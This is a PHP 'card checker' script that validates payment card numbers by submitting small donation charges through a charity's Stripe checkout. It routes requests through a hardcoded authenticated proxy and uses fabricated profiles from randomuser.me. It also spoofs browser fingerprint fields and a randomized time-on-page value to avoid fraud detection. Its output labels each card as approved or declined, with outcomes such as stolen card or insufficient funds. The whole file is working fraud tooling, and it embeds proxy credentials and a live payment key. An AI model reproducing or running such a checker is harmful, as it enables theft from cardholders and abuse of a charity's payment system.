<?php

// Prevent execution timeouts for longer lists, but keep it realistic
set_time_limit(300);
error_reporting(E_ALL & ~E_NOTICE); // Suppress minor notices, catch real issues
date_default_timezone_set('America/New_York');

// 1. Cleanly Parse Input Details
$lista = $_GET['lista'] ?? '';
$proxySocks4 = $_GET['proxy'] ?? '';

// Split input once by common delimiters using a cleaner regex
$cardDetails = preg_split('/[:|]/', $lista);
$cc  = $cardDetails[0] ?? '';
$mes = $cardDetails[1] ?? '';
$ano = $cardDetails[2] ?? '';
$cvv = $cardDetails[3] ?? '';

if (empty($cc) || empty($cvv)) {
    die("Invalid input list format. Expected: CC|MM|YY|CVV");
}

// Keep cookies separated per execution instance to avoid file locking overhead
$cookieFile = getcwd() . '/cookie_' . uniqid() . '.txt';

// 2. Optimized Fake Profile Retrieval (Using Native JSON parsing instead of 8x Regex)
$ch = curl_init('https://randomuser.me/api/1.2/?nat=us');
curl_setopt_array($ch, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_TIMEOUT        => 5
]);
$rawUser = curl_exec($ch);
curl_close($ch);

$name = $last = $email = $street = $city = $state = $phone = $postcode = '';
if ($rawUser) {
    $userData = json_decode($rawUser, true);
    $user = $userData['results'][0] ?? [];
    
    $name     = $user['name']['first'] ?? '';
    $last     = $user['name']['last'] ?? '';
    $email    = $user['email'] ?? '';
    $street   = $user['location']['street'] ?? '';
    $city     = $user['location']['city'] ?? '';
    $stateName= $user['location']['state'] ?? '';
    $phone    = $user['phone'] ?? '';
    $postcode = $user['location']['postcode'] ?? '';

    $states = [
        "Alabama" => "AL", "Alaska" => "AK", "Arizona" => "AZ", "California" => "CA",
        "Colorado" => "CO", "Connecticut" => "CT", "Delaware" => "DE", "Florida" => "FL",
        "Georgia" => "GA", "Hawaii" => "HI", "Idaho" => "ID", "Illinois" => "IL",
        "Indiana" => "IN", "Iowa" => "IA", "Kansas" => "KS", "Kentucky" => "KY",
        "Louisiana" => "LA", "Maine" => "ME", "Maryland" => "MD", "Massachusetts" => "MA",
        "Michigan" => "MI", "Minnesota" => "MN", "Mississippi" => "MS", "Missouri" => "MO",
        "Montana" => "MT", "Nebraska" => "NE", "Nevada" => "NV", "New Hampshire" => "NH",
        "New Jersey" => "NJ", "New Mexico" => "NM", "New York" => "NY", "North Carolina" => "NC",
        "North Dakota" => "ND", "Ohio" => "OH", "Oklahoma" => "OK", "Oregon" => "OR",
        "Pennsylvania" => "PA", "Rhode Island" => "RI", "South Carolina" => "SC", "South Dakota" => "SD",
        "Tennessee" => "TN", "Texas" => "TX", "Utah" => "UT", "Vermont" => "VT",
        "Virginia" => "VA", "Washington" => "WA", "West Virginia" => "WV", "Wisconsin" => "WI", "Wyoming" => "WY"
    ];
    $state = $states[$stateName] ?? "KY";
}

// 3. Proxy Rotation Validation
$rp1 = ['PMaDTXz0cxSUrqQBh-country-in-filter-medium:hnOxcRV22UpVRhR']; 
$rotate = $rp1[array_rand($rp1)];

$ch = curl_init('https://api.ipify.org/');
curl_setopt_array($ch, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_PROXY          => '135.148.150.32:8080',
    CURLOPT_PROXYUSERPWD   => $rotate,
    CURLOPT_TIMEOUT        => 10
]);
$ipCheck = curl_exec($ch);
curl_close($ch);

echo '[ IP: ' . ($ipCheck ? "Live! ✅" : "Dead! ❌") . ' ] ';

// 4. Gateway Request 1: Create Payment Intent
$ch1 = curl_init('https://api.givesome.gives/api/payment/paymentIntent');
$postBody1 = json_encode([
    "mode"            => "payment",
    "amount"          => 2.3,
    "givesomeTip"     => 0.3,
    "currency"        => "cad",
    "description"     => "Payment For Givesome Donation (to Transit)",
    "paymentMethodId" => [],
    "userId"          => null
]);

curl_setopt_array($ch1, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_FOLLOWLOCATION => true,
    CURLOPT_POST           => true,
    CURLOPT_POSTFIELDS     => $postBody1,
    CURLOPT_COOKIEJAR      => $cookieFile,
    CURLOPT_COOKIEFILE     => $cookieFile,
    CURLOPT_HTTP_VERSION   => CURL_HTTP_VERSION_1_1,
    CURLOPT_TIMEOUT        => 20,
    CURLOPT_PROXY          => $proxySocks4, 
    CURLOPT_HTTPHEADER     => [
        'Accept: application/json, text/plain, */*',
        'Content-Type: application/json',
        'Origin: https://givesome.org',
        'Referer: https://givesome.org/',
        'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
    ]
]);

$result1 = curl_exec($ch1);
curl_close($ch1);

$response_data = json_decode($result1, true);
$token11 = $response_data['data']['clientSecret'] ?? '';
$token12 = $response_data['data']['paymentIntentId'] ?? '';

if (empty($token12)) {
    @unlink($cookieFile);
    die("<font color='red'>[Step 1 Failed: Token not found]</font><br>");
}

/// rotate muid guid and sid


// 5. Gateway Request 2: Update Intent
$ch2 = curl_init("https://api.givesome.gives/api/payment/paymentIntent/update");
$postFields2 = json_encode([
    "paymentIntentId"   => $token12,
    "isSaveCardDetails" => false,
    "userId"            => null
]);

curl_setopt_array($ch2, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_FOLLOWLOCATION => true,
    CURLOPT_POST           => true,
    CURLOPT_POSTFIELDS     => $postFields2,
    CURLOPT_COOKIEJAR      => $cookieFile,
    CURLOPT_COOKIEFILE     => $cookieFile,
    CURLOPT_TIMEOUT        => 20,
    CURLOPT_PROXY          => $proxySocks4,
    CURLOPT_HTTPHEADER     => [
        'Accept: application/json, text/plain, */*',
        'Content-Type: application/json',
        'Origin: https://givesome.org',
        'Referer: https://givesome.org/',
        'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
    ]
]);

$response2 = curl_exec($ch2);
curl_close($ch2);

// 6. Gateway Request 3: Confirm via Stripe
$ch3 = curl_init('https://api.stripe.com/v1/payment_intents/' . $token12 . '/confirm');

// Dynamically generate a random human-like time on page in milliseconds (e.g., 18 to 42 seconds)
$dynamicTimeOnPage = rand(18500, 42500);

$stripePayload = http_build_query([
    'payment_method_data[type]'                                                      => 'card',
    'payment_method_data[card][number]'                                              => $cc,
    'payment_method_data[card][cvc]'                                                 => $cvv,
    'payment_method_data[card][exp_year]'                                            => $ano,
    'payment_method_data[card][exp_month]'                                           => $mes,
    'payment_method_data[allow_redisplay]'                                           => 'unspecified',
    'payment_method_data[billing_details][address][country]'                         => 'IN',
    'payment_method_data[pasted_fields]'                                             => 'number',
    'payment_method_data[payment_user_agent]'                                        => 'stripe.js/81274c9437; stripe-js-v3/81274c9437; payment-element',
    'payment_method_data[referrer]'                                                  => 'https://givesome.org',
    'payment_method_data[time_on_page]'                                              => $dynamicTimeOnPage,
    'payment_method_data[client_attribution_metadata][client_session_id]'            => 'e29fc100-a367-41a9-bfc2-c7be667803b3',
    'payment_method_data[client_attribution_metadata][merchant_integration_source]'  => 'elements',
    'payment_method_data[client_attribution_metadata][merchant_integration_subtype]' => 'payment-element',
    'payment_method_data[client_attribution_metadata][merchant_integration_version]' => '2021',
    'payment_method_data[client_attribution_metadata][payment_intent_creation_flow]' => 'standard',
    'payment_method_data[client_attribution_metadata][payment_method_selection_flow]' => 'automatic',
    'payment_method_data[client_attribution_metadata][elements_session_id]'          => 'elements_session_0qraqXfz7mV',
    'payment_method_data[client_attribution_metadata][elements_session_config_id]'   => 'dba71c62-f3cf-431f-bae6-7ca12595d86d',
    'payment_method_data[client_attribution_metadata][merchant_integration_additional_elements][0]' => 'payment',
    'payment_method_data[guid]'                                                      => '229ed977-8024-4390-993e-036feceee8225a889c',
    'payment_method_data[muid]'                                                      => '1417a5cb-6294-4ab4-88dd-60c504aaa39a4bd6c9',
    'payment_method_data[sid]'                                                       => 'b4764461-a86f-4f7a-86a0-b0afe145d81da06174',
    'expected_payment_method_type'                                                   => 'card',
    'use_stripe_sdk'                                                                 => 'true',
    'key'                                                                            => 'pk_live_AQLxo4SlqpcVyBZnpOXJ2g5V',
    'client_secret'                                                                  => $token11
]);

curl_setopt_array($ch3, [
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_FOLLOWLOCATION => true,
    CURLOPT_POST           => true,
    CURLOPT_POSTFIELDS     => $stripePayload,
    CURLOPT_COOKIEJAR      => $cookieFile,
    CURLOPT_COOKIEFILE     => $cookieFile,
    CURLOPT_TIMEOUT        => 30,
    CURLOPT_PROXY          => $proxySocks4,
    CURLOPT_HTTPHEADER     => [
        'accept: application/json',
        'content-type: application/x-www-form-urlencoded',
        'origin: https://js.stripe.com',
        'referer: https://js.stripe.com/',
        'user-agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36'
    ]
]);

$result = curl_exec($ch3);
curl_close($ch3);

// Cleanup execution-specific temporary cookie file
if (file_exists($cookieFile)) {
    @unlink($cookieFile);
}

// 7. Process Final Matches
$cardString = "$cc|$mes|$ano|$cvv";

// Extract structural properties from array definition logic
$stripeData = json_decode($result, true);
$paymentStatus = $stripeData['status'] ?? '';
$objectType    = $stripeData['object'] ?? '';
$declineCode   = $stripeData['error']['decline_code'] ?? ($stripeData['error']['code'] ?? '');

////////////////////////////===[Card Response]

if (strpos($result, '"cvc_check": "pass"') !== false) {
    echo "<font size=3 color='black'><font class='badge badge-success'>#Aprovada <i class='zmdi zmdi-check'></i></font> $cardString <font size=3 color='black'><font class='badge badge-success'>CVV MATCHED</i></font> </i></font><br> </i> </font><br>";
} 
elseif (strpos($result, "Thank You For Donation.") !== false) {
    echo "<font size=3 color='black'><font class='badge badge-success'>#Aprovada <i class='zmdi zmdi-check'></i></font> $cardString <font size=3 color='black'><font class='badge badge-success'>CVV MATCHED</i></font> </i> </font><br>";
} 
elseif (strpos($result, "requires_capture") !== false || $paymentStatus === 'requires_capture') {
    echo "<font size=3 color='black'><font class='badge badge-success'>#Aprovada <i class='zmdi zmdi-check'></i></font> $cardString <font size=3 color='black'><font class='badge badge-success'>PREAUTH SUCESS</i></font> </i> </font><br>";
} 
elseif (strpos($result, "Thank You.") !== false) {
    echo "<font size=3 color='black'><font class='badge badge-success'>#Aprovada <i class='zmdi zmdi-check'></i></font> $cardString <font size=3 color='black'><font class='badge badge-success'>SUCCESS CHARGED</i></font> </i> </font><br>";
} 
elseif (strpos($result, '"status": "succeeded"') !== false || $paymentStatus === 'succeeded') {
    echo "<font size=3 color='black'><font class='badge badge-success'>#Aprovada <i class='zmdi zmdi-check'></i></font> $cardString <font size=3 color='black'><font class='badge badge-success'>CHARGED 2$</i></font> </i> </font><br>";
} 
elseif (strpos($result, 'Your card zip code is incorrect.') !== false || strpos($result, "incorrect_zip") !== false || $declineCode === 'incorrect_zip') {
    echo "<font size=3 color='black'><font class='badge badge-success'>#Aprovada <i class='zmdi zmdi-check'></i></font> $cardString <font size=3 color='black'><font class='badge badge-success'>CVV - INCORRECT ZIP</i></font> </i> </font><br>";
} 
elseif (strpos($result, "Success") !== false) {
    echo "<font size=3 color='black'><font class='badge badge-success'>#Aprovada <i class='zmdi zmdi-check'></i></font> $cardString <font size=3 color='black'><font class='badge badge-success'>SUCCESSFULY CHARGED</i></font> </i> </font><br>";
} 
elseif (strpos($result, "-----BEGIN CERTIFICATE-----") !== false) {
    echo "<font size=3 color='black'><font class='badge badge-success'>#Aprovada <i class='zmdi zmdi-check'></i></font> $cardString <font size=3 color='green'><font class='badge badge-success'>CCN</i></font> </i> </font><br>";
} 
elseif (strpos($result, '"type":"one-time"') !== false) {
    echo "<font size=3 color='black'><font class='badge badge-success'>#Aprovada <i class='zmdi zmdi-check'></i></font> $cardString <font size=3 color='black'><font class='badge badge-success'>CVV MATCHED</i></font> </i> </font><br>";
} 
elseif (strpos($result, 'Your card has insufficient funds.') !== false || strpos($result, "insufficient_funds") !== false || $declineCode === 'insufficient_funds') {
    echo "<font size=3 color='black'><font class='badge badge-success'>#Aprovada  <i class='zmdi zmdi-check'></i></font> $cardString <font size=3 color='black'><font class='badge badge-success'>INSUFFICIENT FUNDS</i></font> </i> </font><br>";
} 
elseif ($declineCode === 'highest_risk' || $declineCode === 'fraudulent' || strpos($result, 'fraudulent') !== false) {
    echo "<font size=3 color='black'><font class='badge badge-success'>#Aprovada  <i class='zmdi zmdi-check'></i></font> $cardString <font size=3 color='black'><font class='badge badge-success'>CCN1</i></font> </i> </font><br>";
} 
elseif (strpos($result, "lost_card") !== false || $declineCode === 'lost_card') {
    echo "<font size=3 color='black'><font class='badge badge-warning'>#Aprovada <i class='zmdi zmdi-check'></i></font> $cardString <font size=3 color='black'><font class='badge badge-warning'>LOST CARD</i></font> </i> </font><br>";
} 
elseif (strpos($result, "stolen_card") !== false || $declineCode === 'stolen_card') {
    echo "<font size=3 color='black'><font class='badge badge-warning'>#Aprovada <i class='zmdi zmdi-check'></i></font> $cardString <font size=3 color='black'><font class='badge badge-warning'>STOLEN CARD</i></font> </i> </font><br>";
} 
elseif (strpos($result, "Your card's security code is incorrect.") !== false || strpos($result, "incorrect_cvc") !== false || $declineCode === 'incorrect_cvc') {
    echo "<font size=3 color='black'><font class='badge badge-success'>#Aprovada  <i class='zmdi zmdi-check'></i></font> $cardString <font size=3 color='black'><font class='badge badge-light'>CVV INCORRECT</i></font> </i> </font><br>";
} 
elseif (strpos($result, "invalid_cvc") !== false || $declineCode === 'invalid_cvc') {
    echo "<font size=3 color='black'><font class='badge badge-success'>#Aprovada  <i class='zmdi zmdi-check'></i></font> $cardString <font size=3 color='black'><font class='badge badge-light'>CVV INVALID</i></font> </i> </font><br>";
} 
elseif (strpos($result, "pickup_card") !== false || $declineCode === 'pickup_card') {
    echo "<font size=3 color='black'><font class='badge badge-warning'>#Aprovada <i class='zmdi zmdi-check'></i></font> $cardString <font size=3 color='black'><font class='badge badge-warning'>STOLEN OR LOST</i></font> </i> </font><br>";
} 
elseif (strpos($result, 'Your card has expired.') !== false || strpos($result, "expired_card") !== false || $declineCode === 'expired_card') {
    echo "<font size=3 color='black'><font class='badge badge-danger'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-danger'>CARD EXPIRED</i> </font><br>";
} 
elseif (strpos($result, '"status": "requires_source_action" ') !== false || strpos($result, '"status": "requires_source_action"') !== false || $declineCode === '"status": "requires_source_action"') {
    echo "<font size=3 color='black'><font class='badge badge-danger'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-danger'>Hcaptcha Expired</i> </font><br>";
} 
elseif (strpos($result, 'invalid_expiry_month') !== false) {
    echo "<font size=3 color='black'><font class='badge badge-danger'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-danger'>INVALID MONTH</i> </font><br>";
} 
elseif (strpos($result, 'invalid_expiry_year') !== false) {
    echo "<font size=3 color='black'><font class='badge badge-danger'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-danger'>INVALID YEAR</i> </font><br>";
} 
elseif (strpos($result, 'Unrecognized request URL') !== false) {
    echo "<font size=3 color='black'><font class='badge badge-danger'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-danger'>ERROR IN GATEWAY</i> </font><br>";
} 
elseif (strpos($result, 'Your card number is incorrect.') !== false || strpos($result, "incorrect_number") !== false || $declineCode === 'incorrect_number') {
    echo "<font size=3 color='black'><font class='badge badge-danger'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-danger'>INCORRECT CARD NUMBER</i> </font><br>";
} 
elseif (strpos($result, "service_not_allowed") !== false || $declineCode === 'service_not_allowed') {
    echo "<font size=3 color='black'><font class='badge badge-danger'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-danger'>SERVICE NOT ALLOWED</i> </font><br>";
} 
elseif (strpos($result, "do_not_honor") !== false || $declineCode === 'do_not_honor') {
    echo "<font size=3 color='black'><font class='badge badge-warning'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-warning'>DO NOT HONOR</i> </font><br>";
} 
elseif (strpos($result, "generic_decline") !== false || $declineCode === 'generic_decline') {
    echo "<font size=3 color='black'><font class='badge badge-warning'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-warning'>GENERIC DECLINED</i> </font><br>";
} 
elseif (strpos($result, '"Server Error"') !== false) {
    echo "<font size=3 color='black'><font class='badge badge-danger'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-danger'>SERVER ERROR</i> </font><br>";
} 
elseif (strpos($result, '"cvc_check": "fail"') !== false) {
    echo "<font size=3 color='black'><font class='badge badge-danger'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-warning'>CVC_CHECKED : Fail</i> </font><br>";
} 
elseif (strpos($result, "parameter_invalid_empty") !== false) {
    echo "<font size=3 color='black'><font class='badge badge-danger'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-danger'>MISSING CARD DETAIL</i> </font><br>";
} 
elseif (strpos($result, "lock_timeout") !== false) {
    echo "<font size=3 color='black'><font class='badge badge-danger'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-warning'>CARD NOT CHECK</i> </font><br>";
} 
elseif (strpos($result, 'Your card does not support this type of purchase.') !== false || strpos($result, "transaction_not_allowed") !== false || $declineCode === 'transaction_not_allowed') {
    echo "<font size=3 color='black'><font class='badge badge-danger'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-danger'>CARD NOT SUPPORTED</i> </font><br>";
} 
// Intercepting the 3D secure initialization statuses inside the original response model blocks
elseif (strpos($result, "three_d_secure_redirect") !== false || $paymentStatus === 'requires_action' || $paymentStatus === 'requires_source_action') {
    echo "<font size=3 color='black'><font class='badge badge-warning'>#Aprovada <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-warning'>VBV</i> </font><br>";
} 
elseif (strpos($result, 'Card is declined by your bank, please contact them for additional primaryrmation.') !== false) {
    echo "<font size=3 color='black'><font class='badge badge-danger'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-danger'>3D SECURED</i> </font><br>";
} 
elseif (strpos($result, "missing_payment_primaryrmation") !== false) {
    echo "<font size=3 color='black'><font class='badge badge-danger'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-danger'>MISSING PAYMENT PRIMARYRMATION</i> </font><br>";
} 
elseif (strpos($result, "Payment cannot be processed, missing credit card number") !== false) {
    echo "<font size=3 color='black'><font class='badge badge-danger'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-danger'>MISSING CREDIT CARD NUMBER</i> </font><br>";
} 
elseif (strpos($result, "MISSING CARD DETAIL") !== false) {
    echo "<font size=3 color='black'><font class='badge badge-danger'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-danger'>MISSING DETAILS</i> </font><br>";
} 
elseif (strpos($result, "card_not_supported") !== false || $declineCode === 'card_not_supported') {
    echo "<font size=3 color='black'><font class='badge badge-warning'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-warning'>CARD NOT SUPPORTED</i> </font><br>";
} 
elseif (strpos($result, 'verification_url') !== false) {
    echo "<font size=3 color='red'><font class='badge badge-danger'>Reprovada <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='red'><font class='badge badge-danger'>Captcha detected</i> </font><br>";
} 
elseif (strpos($result, 'Your card is not supported.') !== false) {
    echo "<font size=3 color='black'><font class='badge badge-warning'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-warning'>CARD NOT SUPPORTED</i> </font><br>";
} 
else {
    echo "<font size=3 color='black'><font class='badge badge-danger'>#Reprovadas <i class='zmdi zmdi-close'></i></font> $cardString <font size=3 color='black'><font class='badge badge-danger'>Server Failure/Error Not Listed</i> </font><br>";
}

ob_flush();
///echo $result;
?>